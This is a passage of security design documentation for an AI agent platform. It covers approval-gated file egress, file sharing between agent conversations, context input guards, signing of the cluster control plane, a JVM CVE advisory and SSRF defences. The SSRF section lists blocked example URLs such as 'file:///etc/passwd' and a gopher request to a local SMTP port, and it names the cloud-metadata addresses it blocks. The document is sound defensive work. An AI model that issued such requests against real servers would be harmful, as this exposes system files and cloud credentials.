- **Residual risk.** The hook covers file *arguments*. An agent that can read a document and also holds outbound tools (HTTP calls, A2A, MCP) can still send the document's *text*; the control for that is which tools the designer gives such an agent, plus the ordinary tool approvals.

**A2A outbound files** are the first path that uses it ([A2A — Sending files to a peer](a2a-protocol.md#sending-files-to-a-peer)). Every byte of a file that leaves for a peer comes out of `EgressGate`, the one place the decision is made — the A2A sender takes nothing but the gate's `ClearedFile`s, which no other code can construct. The gate requires, in this order and all at once:

- **Designer opt-in** (the peer's `files.allow`), and **an approval to ask for**: tool HITL on and the agent's *effective* tool-approval config with a non-empty `requireApproval`. Without the latter the `attachments` argument is not even offered (design question Q5: unavailable, not operator-overridable).
- **The approval itself.** The tool's mandatory rule (`file-egress`, `ANY_PERMITTED_APPROVER`) pauses every call whose `attachments` is non-empty — or unreadable: the rule and the executor share one strict parser, which also refuses duplicate keys, so the paused call and the executed call cannot be read differently. The gate then refuses unless the call is running as the approved execution of a mandatorily gated call (`ApprovedCallScope.attribution()`), so a call that reached the executor any other way sends nothing.
- **Per file, on the root:** an exact listed name (never a listing number), a whole file (no page ranges yet), not withheld (when the store cannot say which files are, the whole call is refused), readable, and owned by this conversation or its own user. A file another user owns never leaves; a team file only when the operator's `eddi.documents.team-library.allow-external-share` and the team's own `allowExternalShare` both allow it (both default to refusing). One refusal refuses the call: an approver approved the call with every file it names.
- **Bounded:** the peer's media types, `eddi.attachments.max-per-turn` files and `eddi.a2a.files.outbound.max-bytes-per-call` bytes per call (a peer may only lower it), checked on the listed sizes and again on the loaded bytes.
- **Inline bytes only.** There is no code path that puts a URL into an outbound file part, so no peer is ever handed a link into this deployment. A pre-0.2 peer gets no files at all.
- **Recorded** in the conversation's audit ledger (`attachment.egress`: destination, media types, sizes, approver; no names, refs or bytes) and counted in `eddi_a2a_files_total{direction="outbound"}`.

---

### Files between conversations

A stored attachment's `storageRef` is a capability: whoever holds it, and a conversation that may read it, can have its bytes forwarded to a model. So a model never handles one. Every path that hands a file from one conversation to another (today the nested-group pass-through; delegation, group tasks, handoff, A2A and MCP as they gain file arguments) goes through `AttachmentShareService`, which enforces one rule. The service has two entry points: `share()` does the whole job, while the nested-group pass-through today asks only its read check (`whyNotReadable()`) and grants access itself, so the bounds and the audit and metrics entries below apply to callers of `share()` and not (yet) to that pass-through:

- **Names in, capabilities never.** A model names entries of its *own* conversation's listing — the files `IAttachmentStore.listAccessible` returns for it (owned or granted), minus the ones it withholds because an input guardrail refused the turn they came with. It never supplies a `storageRef`, a source conversation or a target conversation: the source is the conversation the tool is bound to, the target one that server code created.
- **The listing is checked, not trusted.** A listing records the conversation it was built for and the files that conversation withholds. A share is refused when the listing was built for another conversation, when the file is withheld (even in a listing assembled by hand), and when the source can no longer read the file (`mayRead`: owner or grantee) — so a stale or foreign listing widens nothing. While the store cannot say which files are withheld, no listing is built and every name is refused with a request to try again. Each of the others is refused as `not found`, the same answer as a file that does not exist, and the file's name is not echoed.
- **Bounded.** Files per share, shares per turn (counted on the conversation's step, so a model cascade cannot multiply it) and a hop limit; a refusal uses no slot. Parts of a file cannot be shared yet.
- **Recorded.** Each share is one audit entry (`taskId` `attachment.share`) in the *source* conversation's ledger — target conversation and agent, reason, MIME type, size; no bytes, no file name and no `storageRef`, because the entry is returned to its owner and a reference is a capability — and `eddi_attachment_shared_total{path}` / `eddi_attachment_share_refused_total{reason}`.

A grant is on the file's root and lets the receiving conversation read the whole file through `readAttachment`. See [attachments-guide.md → Sharing between agents](attachments-guide.md#sharing-between-agents--the-rule).

**Delegation** (`converse_with_agent` with `attachments`, opt-in per agent with `documents.sharing.delegation`) calls `share()`. Its target is the conversation the call starts, or one the calling conversation started earlier, as recorded on its own steps (`delegation:started`). A model-supplied `conversationId` it did not start gets no file, even when the same user owns it: ownership says nothing about which agent sits behind the conversation now. The hop count travels in the reserved context key `attachmentShareDepth`, and the sender's hop limit in `attachmentShareDepthMax` — a delegate applies the stricter of that and its own `maxDepth`, so a looser delegate cannot carry a file further than the agent that first shared it allowed. Clients can set neither unless an operator permits `attachmentShareDepth`, which permits its extension too (`eddi.conversation.client-context.permitted-reserved-keys`). The same holds for `delegate_to_group`: every member turn of the discussion it starts carries the consumed hop count and the ceiling in those same context keys, so a group member cannot carry a file further than the agent that handed it to the group allowed. A delegate that can read a file and also holds outbound tools can still send its text elsewhere; which tools such an agent gets is the designer's control.

---

### Client turn context

A chat client sends `context` with a conversation start and with every turn (`POST /agents/{agentId}/start`, `POST /agents/{conversationId}`, its streaming twin, managed conversations — role `eddi-user`, or anyone when authentication is off). Context is a map of named, typed values that templates and behavior rules read, so it is untrusted input with a long reach. What a client may send, enforced by `ClientContextGuard` and `RestAgentEngine` at those entry points:

- **No engine-reserved keys.** The keys EDDI sets when it drives a conversation itself (`groupId`, `delegationDepth`, `selfContinuation`, …), and any key that starts with one, are dropped. See [Reserved Context Keys](passing-context-information.md#reserved-context-keys).
- **No agent reply.** An `output*` entry of type `object` is how an httpcall's `postResponse` hands the output step the agent's reply. From a client it would put the client's text into the conversation log as the agent's message, so it is dropped too. The output step decides what counts as a reply with the same predicate the guard drops, so the two cannot drift apart.
- **No `inputFiles`.** The legacy multimodal key turned client URLs into model content parts with no URL check, and Ollama's client fetched them from inside the EDDI JVM — loopback ports, `file:` URLs, each with a distinguishable error. It is refused with `400 INVALID_CONTEXT`; files go through the `attachment_<n>` pipeline, which checks every URL ([SSRF Protection](#ssrf-protection--urlvalidationutils)) before downloading it or handing it to a provider that fetches by URL. Turns stored with `inputFiles` earlier are shown in the log (http and https only, malformed entries skipped) and never sent to a model.
- **Bounded size.** 100 entries, 200,000 characters per value and 500,000 in all by default (`eddi.conversation.client-context.max-entries` / `max-entry-chars` / `max-total-chars`), answered `413 input_too_large` before the turn runs, the managed endpoint included. The entry count is there because every entry is stored as a datum of its own: 120,000 empty entries (432,012 characters) made one turn too large for a MongoDB document, and the turn was lost while the client got `200`. These limits bound one turn; a conversation that grows over many turns is a matter for the conversation's own size limit. Without them a context value as large as the HTTP body limit was stored with the turn — in the step and in the turn's output, the copy clients read. (A third copy, the step datum's one-element `possibleResults`, is no longer written.)
- **No NUL in keys.** A context key, or a key inside an object value at any depth, that contains U+0000 is refused with `400 INVALID_CONTEXT`: on MongoDB such a key is a BSON field name, which cannot hold the character, so the turn would run and then fail to save. A NUL in a *value* is accepted (PostgreSQL stores U+FFFD in its place, see [Architecture](architecture.md#differences-the-postgresql-boundary-hides)).
- **No engine names.** Context entries are also placed at the **top level** of the template data (`{language}` as well as `{context.language}`), but never under a name the engine fills: `vars`, `snippets`, `properties`, `memory`, `conversationLog` and `context` itself. A client entry named `vars` therefore cannot stand in for the deployment's global variables — an httpcall URL built from `{vars.apiHost}` stays the operator's — nor `properties` for a conversation's properties on a turn before the first one is set. The entry stays readable as `{context.vars}`. For `userInfo` and `conversationInfo` a client object is kept (as a copy) without its `userId` / `conversationId` / `agentId` / `agentVersion`, and the engine writes its own over it; those four are never the client's, even on a turn where the engine has no value for one, and a client value that is not an object is ignored, so it cannot blank them. (Until 2026-12 a context entry won over `vars` and `snippets`; see `MemoryItemConverter`.)

Context EDDI itself puts into a conversation — a group member's transcript, a schedule's fire, an inbound mail or webhook event — reaches `IConversationService` directly and is not subject to these client rules.

---

### Cluster control plane (NATS)

In cluster mode the nodes steer each other over NATS: node RPCs (cancel, drain, GDPR stop,
forwarding of dead letters) and cluster events (deployments, secret rotations, cache
evictions). Every node holds the same NATS credentials, so without more those credentials
alone control every node. Set `eddi.cluster.signing.key` — a random value of at least 32
characters, the same on every node and kept outside NATS — and every RPC, reply and event is
signed with HMAC-SHA256 over its subject, a timestamp, a nonce and its body hash; a node
refuses what does not verify (constant-time comparison), what is older than the window, and a
nonce it has already seen. `eddi.cluster.signing.required=true` also refuses unsigned
messages once every node signs. Without a key a WARN is logged at boot and nothing changes
for existing installs. Webhook delivery de-duplication fails closed while NATS is unreachable
(`eddi.cluster.degraded.nonces=reject`, the default). Details, the threat model and the
rolling-upgrade order: [Clustering](clustering.md#signed-control-plane).

## JVM Advisory: Java4Shell (CVE-2026-114938)

**The pinned base images now carry a fixed JDK. The interim flag stays for now as a second line of defence; see [removing the flag](#removing-the-flag) below.**

[CVE-2026-114938](https://access.redhat.com/security/vulnerabilities/RHSB-2026-018) is memory corruption in OpenJDK's accelerated Base64 decoder (`java.util.Base64.Decoder`). Malformed input can crash the JVM or run code in it, with no login, on hosts where all of these hold:

- **JDK:** OpenJDK 17.0.6 or later without the fix. The fixed builds are 25.0.5.1 and 21.0.13.1.
- **CPU:** x86-64 with AVX-512 VBMI: Intel Ice Lake or later, AMD Zen 4 or later. This covers AWS C6i/M6i/R6i and C7i/M7i/R7a, and GCP C3/C4/N4. ARM64 is not affected.

EDDI decodes attacker-controlled Base64 before authentication:

- MIME encoded words and DKIM signatures of inbound mail
- webhook signature headers

Keycloak decodes Base64 before any login too. Code running in the EDDI process can read everything EDDI can: the database, the vault master key and, through it, every stored secret.

| Image | JDK in the pinned base | Mitigation shipped |
| --- | --- | --- |
| `labsai/eddi` | OpenJDK 25.0.5.1 (UBI 10 `openjdk-25-runtime:1.24-21`, confirmed with `java -version`), fixed | `-XX:-UseBASE64Intrinsics` on `JDK_JAVA_OPTIONS` |
| Demo image | Temurin 25.0.5.1+2, fixed | The same flag on the `java` ENTRYPOINT |
| Keycloak 26.8.4, pinned by digest (compose `auth` overlay, Helm, kustomize `auth` overlay) | OpenJDK 21.0.13.1 (confirmed with `java -version`), fixed | `JAVA_OPTS_APPEND=-XX:-UseBASE64Intrinsics` |

Images built before these pins (every EDDI image up to and including 6.7.0, Keycloak 26.8.0, and any `26.8.2` pulled before 2026-11-19, when that tag was rebuilt) carry a vulnerable JDK.

The flag switches off only the vulnerable path: Base64 decoding falls back to plain Java. `-XX:UseAVX=2` is Red Hat's alternative, but a JVM on ARM64 refuses to start with it.

**For a deployment running an older image,** add the flag yourself:

- **EDDI:** if you do not set `JDK_JAVA_OPTIONS` yourself, set it to `--add-modules=jdk.incubator.vector -XX:+ExitOnOutOfMemoryError -XX:-UseBASE64Intrinsics`. Setting the variable replaces the image's value, so keep the first two flags. If you already set it (for example for a custom truststore), append `-XX:-UseBASE64Intrinsics` to your existing value and keep your other options.
- **Keycloak:** append `-XX:-UseBASE64Intrinsics` to `JAVA_OPTS_APPEND`.
- **Demo image:** it carries the flag on its `java` ENTRYPOINT from this release on. An older demo image needs a rebuild or a new `--entrypoint`.

A changed setting does not reach a running JVM. Recreate each affected container or pod so that it starts with the new flags: `docker compose up -d --force-recreate <service>` for Compose, `kubectl rollout restart` for a Deployment or StatefulSet (a `helm upgrade` that changes the pod template does this itself). Then check the running JVM, not the environment:

```bash
docker exec <container> jcmd <java pid> VM.flags -all | grep UseBASE64Intrinsics   # expect: = false
grep -o avx512vbmi /proc/cpuinfo | head -1                                           # on the host: empty = not affected
```

`jcmd -l` inside the container lists the Java processes. In the Keycloak image, pid 1 is the start script, not the JVM. The demo image is a JRE without `jcmd`, but its `java` is pid 1, so the flag is on its command line:

```bash
docker exec <container> sh -c 'tr "\0" "\n" < /proc/1/cmdline | grep -x -e -XX:-UseBASE64Intrinsics'   # expect: the flag, printed back
```

### Removing the flag

The pins above meet the condition below, and `java -version` inside each pinned image confirmed it on 2026-11-21 (25.0.5.1, 25.0.5.1+2 and 21.0.13.1). The flag still protects a deployment that overrides the Keycloak image or still runs an earlier pull of the same tag, so it is removed in a change of its own. Remove the flag from all five places, and delete `Java4ShellMitigationTest`, only when **all three** pinned bases carry a fixed JDK: the UBI `openjdk-25-runtime` digest (25.0.5.1 or later), the `eclipse-temurin:25-jre` digest of the demo image (25.0.5.1 or later) and the Keycloak image (JDK 21.0.13.1 or later). Moving one pin does not fix the others. The test fails the build whenever the flag is missing, so it goes in the same change.

## Caller Identity Forwarding — `CallerIdentityResolver`

**Applies to:** apicall headers, and an MCP server's `apiKey`, that reference `${caller:token}` / `${caller:userId}`.

An agent that calls an API needs a credential. Baking a static one into the
config is the wrong shape when the API is EDDI's own: an OIDC token expires
within the hour, cannot be least-privilege, and attributes every action to a
single synthetic principal. Instead, a header may reference the authenticated
caller, and EDDI substitutes that user's own token while building the request.

```json
"headers": { "Authorization": "Bearer ${caller:token}" }
```

Forwarding a user's token is only safe under strict conditions, so resolution
fails the call loudly rather than degrading quietly:

| Control | Behaviour |
| ------- | --------- |
| **Author-written chain only** | With authorization on, the token is released only from a turn whose agent version and running workflow version were both saved by `eddi.caller-identity.author-roles` (the store-owned `callerTokenAuthor` mark), and only those roles may save a workflow or agent that runs a `${caller:token}` configuration — not just the configuration itself. A version stored before this check carries no mark and releases nothing until an author saves it again, unless `eddi.caller-identity.grandfather-pre-upgrade-versions=true` accepts such versions deliberately (which reopens the gap for any chain an editor assembled before the upgrade); a startup warning lists the affected agents. See [Who may assemble around it](httpcalls.md#who-may-assemble-around-it). |
| **Same-origin only** | The token is released only when the outbound call targets the exact `scheme://host:port` the caller addressed. That origin comes from the inbound request, never from configuration — so an agent config naming a third-party host cannot exfiltrate the token, and no allow-list is required for this to hold by default. |
| **Headers only** | A token reference in a query parameter, request body or request path is rejected — only a header is ever substituted. `${caller:userId}` is permitted in headers and query parameters. |
| **Authenticated turns only** | The identity is captured from the request driving the turn. Scheduled jobs and triggers have no caller and cannot satisfy the reference. |
| **Not in a shared group discussion** | A turn that answers into a [discussion other people take part in](group-conversations.md#discussions-other-people-take-part-in), or one whose participants cannot be read, gets no token (metric outcome `shared_discussion`). |
| **Fails closed** | An unsatisfiable reference throws rather than resolving to an empty string, which would send `Bearer ` and surface downstream as a confusing `401`. |
| **Never persisted** | Resolution happens while building the request; `RequestRedactor.redactRequestMap` redacts the URI, headers, query parameters and body before the request is written to conversation memory. |

**Thread safety.** A conversation turn is built on the request thread but
executed on pool threads, where request-scoped beans no longer resolve. The
identity is captured while the request context is live and bound to the
executing thread by `CallerIdentityContext`, always cleared in a `finally` —
those threads are reused across conversations, so a leaked binding would be
readable by the next caller's turn.

**Team subjects travel as a snapshot.** The captured identity also carries the
caller's team subjects (`team:<group path>`, the personal space excluded), read
from the request's token with the same derivation the REST access checks use
(`CallerSpaces.teamSubjectsOf`). That snapshot is what code running inside a turn
— a tool on a virtual thread, where no token can be read — asks for the current
caller's teams. It is taken once at the request boundary, never refreshed during
the turn, never persisted, and never filled from the user directory's last-seen
memberships. It fails closed: a turn without a request token behind it
(a schedule, a team cadence, a HITL resume approved by somebody other than the
conversation's owner) has no teams. An approver who is not the owner is bound
without their teams, so the calls they approved run with their token but never
admit the owner's turn through a team only the approver belongs to.
`CallerIdentity.toString()` names neither the token nor any team.

Set `eddi.caller-identity.enabled=false` to forbid the feature outright.

---

## SSRF Protection — `UrlValidationUtils`

**Applies to:** PDF Reader, Web Scraper, and any future tool that fetches remote
resources — **always**, with no configuration.

The `uri` of an inbound A2A file part (`eddi.a2a.files.inbound=inline-and-uri`,
off by default) is the same case: a remote peer chooses it. It is fetched
through `OutboundHttp` under `SsrfPolicy.STRICT`, on the URL and on every
redirect hop. The fetch sends no credentials, refuses a URI with user info or a
scheme other than `http`/`https`, and reads at most
`eddi.attachments.max-size-bytes`. The peer learns only that the URI could not be
fetched, never why. See [A2A — file parts](a2a-protocol.md#file-parts).

An **upload by URL** (`POST /conversations/{id}/attachments/from-url`, only with
large uploads on — `eddi.attachments.large.max-size-bytes` above `0`) is the
same case again: the caller chooses the URL. It is fetched through `OutboundHttp`
with the `default` profile, so `SsrfPolicy.STRICT` applies to the URL and every
redirect hop; only `http`/`https`; the body is capped at the large limit and
written to the document work directory, whose disk budget it reserves first;
the response's `Content-Type` is ignored and the file judged by its first bytes
(PDF only by default); each user may run
`eddi.attachments.large.max-concurrent-url-fetches-per-user` (1) fetches at once
per instance. Both this limit and the disk budget are the instance's own: the
user's storage quota is reserved only after the download, so it bounds what is
stored, not what a user may be fetching on several instances at once. The URL is
logged without its query. Large multipart uploads keep the 411 refusal of chunked
bodies, and their body limit is raised for the upload route only. See
[Large uploads](attachments-guide.md#large-uploads).

Server-Side Request Forgery (SSRF) occurs when an attacker tricks a server-side application into making requests to internal services. EDDI prevents this with `UrlValidationUtils.validateUrl(url)`:

> ### ⚠️ Configured outbound calls are a separate, opt-in case
>
> The validation described in this section is unconditional for **tool** URLs,
> because those are chosen by the LLM and therefore attacker-influenceable. It is
> **not** applied by default to outbound calls whose target comes from *your own
> configuration*, because those routinely and legitimately address internal hosts
> (`http://billing.internal/api`, a local Ollama, an in-cluster pgvector), which
> the validator would reject.
>
> Turn it on with:
>
> ```properties
> eddi.security.ssrf-protection.enabled=true   # default: false
> ```
>
> **What the switch covers.** It is one global switch for every configured outbound
> target, not for httpCalls alone:
>
> | Target | Checked by | `allowed-hosts` admits an internal host |
> |---|---|---|
> | httpCalls | `ApiCallExecutor` | Yes |
> | LLM provider `baseUrl`/`endpoint`/`apiEndpoint` (every builder), embedding endpoints | `OutboundTargetPolicy` | Yes; so does this deployment's own origin (`eddi.self.base-url`) |
> | Vector-store hosts: pgvector, Qdrant, every host of a MongoDB connection string, Elasticsearch, Chroma | `OutboundTargetPolicy` (`EmbeddingStoreFactory`) | Yes |
> | OpenAPI spec location (endpoint discovery, MCP API tools) and the setup wizard's `llmBaseUrl` | `OutboundTargetPolicy` | Yes; so does EDDI's own origin |
> | MCP servers | `McpToolProviderManager` | Yes, on images newer than 6.7.1. **No** up to and including 6.7.1 (6.6.0, the chart's default, among them): an internal MCP server is refused while protection is on |
> | A2A peers | `A2AToolProviderManager` | Yes, on images newer than 6.7.1. **No** up to and including 6.7.1: an internal A2A peer is refused while protection is on |
>
> So turning it on for an existing deployment that reaches an Ollama, a pgvector
> database, an MCP server or an A2A peer on a private address breaks those calls:
> list those hosts in `allowed-hosts` first. On an image up to and including 6.7.1,
> where MCP servers and A2A peers ignore the list, keep protection off (or give the
> server a public address) for an internal MCP server or A2A peer.
>
> When enabled, `ApiCallExecutor`, `McpToolProviderManager` and
> `A2AToolProviderManager` validate the **fully resolved** target — after
> templating, global variables and vault references have been substituted — and
> stop following redirects, so a `3xx` cannot bounce a permitted request onto an
> internal host.
>
> **Enable it whenever any part of an httpCall URL can be influenced by
> conversation input** (`{properties.x}`, `{memory.current.input}`, a context
> variable). Leave it off only if every outbound target is a fixed literal and you
> genuinely need to reach private addresses.
>
> **A templated host is refused while it is off.** An httpCall whose scheme, host
> or port contains a template expression (`https://{properties.apiHost}`,
> `http://127.0.0.1:{properties.port}`) fails to deploy, and a turn that still
> reaches one fails, with a message naming this flag. A property is routinely
> captured from user input, so without validation of the rendered host the
> chatting user could pick loopback — EDDI's own admin API included. A
> `${vars:…}` reference in the host is still accepted: its value is set by an
> operator. Templating the *path* or query is unaffected; a value in the path may
> not make a segment read `.` or `..` (see
> [Values in the request path](httpcalls.md#values-in-the-request-path)).
>
> **Keep internal APIs with protection on** by listing them:
>
> ```properties
> eddi.security.ssrf-protection.enabled=true
> eddi.security.ssrf-protection.allowed-hosts=billing.internal,10.0.0.5:9200
> ```
>
> Entries are exact `host` or `host:port` values, compared case-insensitively,
> with no wildcards; a bare host matches any port. An httpCall to a listed host
> skips the private-address check but never the cloud-metadata check, and
> redirects stay off. A templated host can then only resolve to a listed host or
> a public one. The allow-list applies to httpCalls and to the configured
> endpoints of the table above. MCP servers and A2A peers honour the same list
> with the same match: a listed server or peer skips the private-address check,
> never the scheme or cloud-metadata check, and neither client follows redirects.
> httpCalls have **no self exception**: an httpCall to
> EDDI's own address (`127.0.0.1:7070`, or whatever `eddi.self.base-url` names —
> the Platform Operator's tools, for one) must be on this list unless that
> address resolves publicly.
>
> **A literal target the check refuses fails at deploy.** With protection on, an
> httpCall whose `targetServerUrl`, or an absolute `request.path`, names a host
> the execution-time check would refuse (loopback, private, `localhost`,
> `*.internal`, not on the allow-list) fails to deploy with a message naming the
> host and the allow-list entry that admits it, rather than deploying and failing
> the first conversation. A cloud-metadata target fails to deploy whatever the
> flag. Deploy and execution share one decision
> (`ApiCallExecutor.checkOutboundTarget`). A templated or `${vars:…}` host is
> left to the check at execution, and so is a host that does not resolve at
> deploy — a failed lookup then is as likely a transient DNS problem as a wrong
> name, so it is logged, not fatal; each call to it is refused until it resolves.
>
> **Lookups are bounded.** The DNS lookup behind this check (deploy and every
> call) gives up after `eddi.security.ssrf-protection.dns-timeout` (default `5s`)
> and counts as "does not resolve", so a slow or black-holed name server cannot
> hold a deploying or conversation thread for the OS resolver's default. It fails
> closed: with protection on the call is refused. Lookups share a small bounded
> pool (`BoundedHostResolver`); when it is full of stuck lookups, further ones are
> refused at once.
>
> **Production warns when it is off.** `AuthStartupGuard` logs a `[SECURITY]`
> WARN at startup in production while `eddi.security.ssrf-protection.enabled` is
> `false`. The default stays `false` because configured targets legitimately reach
> internal hosts (the rule-based reference agent calls `http://localhost:7070`).
>
> **Two Kubernetes paths turn it on; the plain manifests do not.** The
> `k8s/overlays/production` component turns it on. The Helm chart turns it on
> conditionally: it renders `eddi.security.ssrfProtection.enabled` as `true` whenever
> `eddi.oidc.enabled` or `ingress.enabled` is true (an install other people can reach)
> and as `false` when both are off; set the value explicitly to override either way.
> The `k8s/base` ConfigMap and `k8s/quickstart.yaml` keep the application default
> (off).
> `eddi.security.ssrfProtection.allowedHosts` defaults to `127.0.0.1:7070` and
> `localhost:7070`: the allow-list compares the URL's host text exactly, so
> `127.0.0.1` does not admit `localhost`, and the Platform Operator calls
> `127.0.0.1:7070` while the shipped rule-based reference agent's httpCalls target
> `http://localhost:7070`. Both entries keep those working — add your internal
> hosts to the list, because with protection on an in-cluster Service name is
> refused: an httpCall's API, an Ollama at `http://ollama.<ns>.svc:11434`, the
> chart's PostgreSQL used as a pgvector store. **Upgrading a chart install that has
> `ingress.enabled` or `eddi.oidc.enabled` turns protection on** (chart 3.0.0), so
> those calls start failing after the upgrade unless their hosts are listed first.
> An in-cluster MCP server or A2A peer can be listed like any other host on an image
> that carries the MCP and A2A allow-list support described above. Images up to and
> including 6.7.1 do not — among them 6.6.0, the chart's default `appVersion` and the
> tag `k8s/base` pins: there MCP server and A2A peer URLs ignore the list, so an
> install that uses an in-cluster MCP server or A2A peer needs
> `eddi.security.ssrfProtection.enabled=false` until it runs a newer image. The
> `k8s/overlays/production` component sets the same two properties, with the same
> effect on a running install it is applied to, and the Helm value does not reach
> it: on a Kustomize install set `EDDI_SECURITY_SSRF_PROTECTION_ENABLED` to `"false"`
> instead, in the component's `eddi-config` patch or in a `patches:` entry of the
> kustomization that lists the component (those apply after the component's). EDDI reads `eddi-config` only at container start,
> so if the component was already applied, restart the pods after reapplying
> (`kubectl rollout restart deployment/eddi -n eddi`). Docker Compose keeps the application default (service names are
> its internal APIs). The compose files pass `EDDI_SECURITY_SSRF_PROTECTION_ENABLED`
> (default `false`) and `EDDI_SECURITY_SSRF_PROTECTION_ALLOWED_HOSTS` (default
> `127.0.0.1:7070,localhost:7070`) to the container, so setting them in `.env`
> turns it on; `.env.example` carries the commented lines.
>
> **The cloud instance-metadata service is blocked either way.** With protection
> off, httpCalls, MCP servers and A2A peers still refuse
> `169.254.169.254`, `fd00:ec2::254`, `100.100.100.200`, `168.63.129.16`,
> `192.0.0.192`, `metadata.google.internal`, `metadata.goog` and the whole link-local range (`169.254.0.0/16`,
> `fe80::/10`) — including a hostname that resolves there
> (`UrlValidationUtils.rejectCloudMetadataTarget`). The metadata service hands out
> the instance's cloud credentials; nobody configures it as an API. A URL whose
> host the check cannot read is refused too: an `http(s)` URL with an underscore
> in its host (`x_y.example`), a percent-encoded host, or an IP literal with a
> trailing dot (`169.254.169.254.`) has no host to `java.net.URI`, while the
> httpCalls client parses it with `java.net.URL`, resolves it and connects — so a
> registry-style name pointed at `169.254.169.254` used to pass unchecked
> (security review 2026-10-17, H2). Use a standard host name; a Docker service
> name with an underscore needs a hyphenated alias. With protection
> off redirects are still followed, so the httpCalls client checks every redirect
> hop too: a public URL answering `302 Location: http://169.254.169.254/…` fails
> instead of being followed. The MCP client and the A2A client never follow a
> redirect at all, protection on or off: the transport is built with
> `followRedirects(false)` (pinned in `McpToolProviderManager`, held to its word
> by `McpTransportRedirectTest` against an embedded redirecting server), so a
> `3xx` from a configured MCP URL fails the handshake instead of carrying the
> session — and its `Authorization` header — to a host nobody validated. (Until
> 6.6.0 the MCP transport followed redirects: security review 2026-10-15, M2.)
>
> **Configured endpoints beyond httpCalls are covered by the same switch.** LLM
> provider `baseUrl`/`endpoint`/`apiEndpoint` in every builder, embedding
> endpoints, vector-store addresses (Elasticsearch, Chroma as URLs; pgvector,
> Qdrant and every host in a MongoDB connection string as bare hosts, opened as
> raw connections) and the OpenAPI spec location of endpoint discovery and the
> setup wizard all go through `OutboundTargetPolicy`: the metadata service is
> refused always, and with protection on any private, loopback or link-local
> address is too — with two exemptions: a host on
> `eddi.security.ssrf-protection.allowed-hosts` (the same list httpCalls honour),
> and a URL on this deployment's own origin (`eddi.self.base-url`), so an agent
> may still call EDDI's own `/v1` API. The spec document is fetched by EDDI
> itself (`OpenApiSpecFetcher`: every redirect hop checked, body capped at 16 MB)
> rather than by swagger-parser — and so is **every document a `$ref` names**,
> in a downloaded spec or an inline one, recursively (a relative reference resolves against the URL its document was read from, so only a downloaded spec, or a document it references, may use one; an inline spec has no URL, and its external references must be absolute `http(s)` URLs — or import the spec by URL instead):
> `OpenApiRefBundler` fetches each through `OpenApiSpecFetcher` (the same policy
> on every hop, the same 16 MB cap, at most 32 documents and 16 MB together, a
> reference chain at most 16 deep) and inlines the referenced node before
> parsing, so swagger-parser is handed internal (`#/…`) references only and
> never opens a connection. A reference that cannot be fetched under the policy
> refuses the spec, with the reason. A `$ref` is written by the document's
> publisher, not by the editor, so one that names a host on another origin than
> the document holding it must be a public address, an
> `eddi.security.ssrf-protection.allowed-hosts` entry or this deployment
> **whatever `eddi.security.ssrf-protection.enabled` says** — the rule
> swagger-parser's own resolver applied before. A reference on the same origin
> as its document is held to the deployment's policy like the spec itself, so a
> multi-file spec on an internal host still resolves. The rule checks the
> reference's URL and, when the reference was redirected, the URL its content
> was finally read from, so a public reference that redirects to a loopback or
> private address is refused before anything from it is used; the hops in
> between get the deployment's policy, as the spec's do. Until this release
> swagger-parser fetched
> `$ref`s with its own client, whose deny-list missed `100.64.0.0/10` (Alibaba's
> `100.100.100.200`), Azure's `168.63.129.16` and OCI's `192.0.0.192`, ignored
> `eddi.security.ssrf-protection.*`, resolved the host again after checking it,
> followed same-scheme redirects unchecked and read the body without a limit.
> A recursive schema across remote documents is cut where it recurses (an empty
> schema), a relative or `#` reference inside a schema whose `$id` names another base is refused (that base is not tracked), siblings beside a `$ref` are merged with its target (bounds keep the stricter value, `required` and `properties` the union, `enum` the values both allow; any other keyword both set, `type` included, takes the sibling's value; the union of `properties` stops at either side's `additionalProperties`: a property only the other side declares is dropped where that is `false`, which refuses the spec if the merged `required` names it, and merged with it where it is a schema; `patternProperties` are not evaluated and are taken to match nothing), a `$ref` inside literal data (`example`, `examples` arrays, `default`, `const`, `enum`, an Example `value`, a Link Object's `parameters` and `requestBody`, `x-` extensions) is kept as a value and never fetched (in an inline spec only when it is internal (`#…`) or an absolute `http(s)` URL: the editor's own document is checked before bundling over every object, literal data included, so a literal `{"$ref": "customer-record:42"}` or `{"$ref": "./local.json"}` there refuses the spec; a downloaded document is checked over its structure only, and keeps any literal value), a discriminator `mapping` in a referenced document is rewritten to the mapped schema moved into the root's `components.schemas`, the bundled document is capped at 32 M characters while it is written, and a schema `$id` is dropped, since every reference is already
> resolved. A discriminator `mapping` value is resolved by the parser like a
> `$ref`. In the root spec, a mapping value outside the document is refused.
> In a referenced document, an external mapping target is fetched like any
> other reference (the same policy and caps), moved into the root and the
> mapping rewritten to it, so it succeeds when that fetch does. Backstop: the parser runs
> with a remote-reference deny list of `*`, which its checker applies to every
> host before any DNS lookup, so a reference-bearing field the bundler did not
> know about is refused rather than fetched.

### Scheme Allowlist

Only `http` and `https` URLs are accepted. All other schemes are rejected:

| Blocked     | Example                       |
| ----------- | ----------------------------- |
| `file://`   | `file:///etc/passwd`          |
| `ftp://`    | `ftp://internal-server/data`  |
| `jar://`    | `jar:file:///app.jar!/secret` |
| `gopher://` | `gopher://127.0.0.1:25/...`   |

### Private / Internal IP Blocking

DNS resolution is performed and the resolved address is checked before any connection is made:

| Range            | Description                   |
| ---------------- | ----------------------------- |
| `127.0.0.0/8`    | Loopback addresses            |
| `10.0.0.0/8`     | Private network (Class A)     |
| `172.16.0.0/12`  | Private network (Class B)     |
| `192.168.0.0/16` | Private network (Class C)     |
| `169.254.0.0/16` | Link-local (AWS/GCP metadata) |
| `100.64.0.0/10`  | CGNAT (RFC 6598)              |
| `224.0.0.0/4`    | IPv4 multicast                |
| `0.0.0.0/8`      | Unspecified / "this network"  |
| `255.255.255.255` | Limited broadcast (the rest of `240.0.0.0/4` stays reachable) |
| `192.0.0.0/24`   | IETF protocol assignments (RFC 6890) |
| `198.18.0.0/15`  | Benchmarking (RFC 2544)       |
| `fc00::/7`       | IPv6 unique-local (RFC 4193 — covers `fc00::/8` and `fd00::/8`) |
| `fe80::/10`      | IPv6 link-local               |
| `::1`            | IPv6 loopback                 |
| `64:ff9b:1::/48` | NAT64 local-use prefix (RFC 8215) — blocked whole, since where the IPv4 address sits inside it depends on the prefix length the network chose |

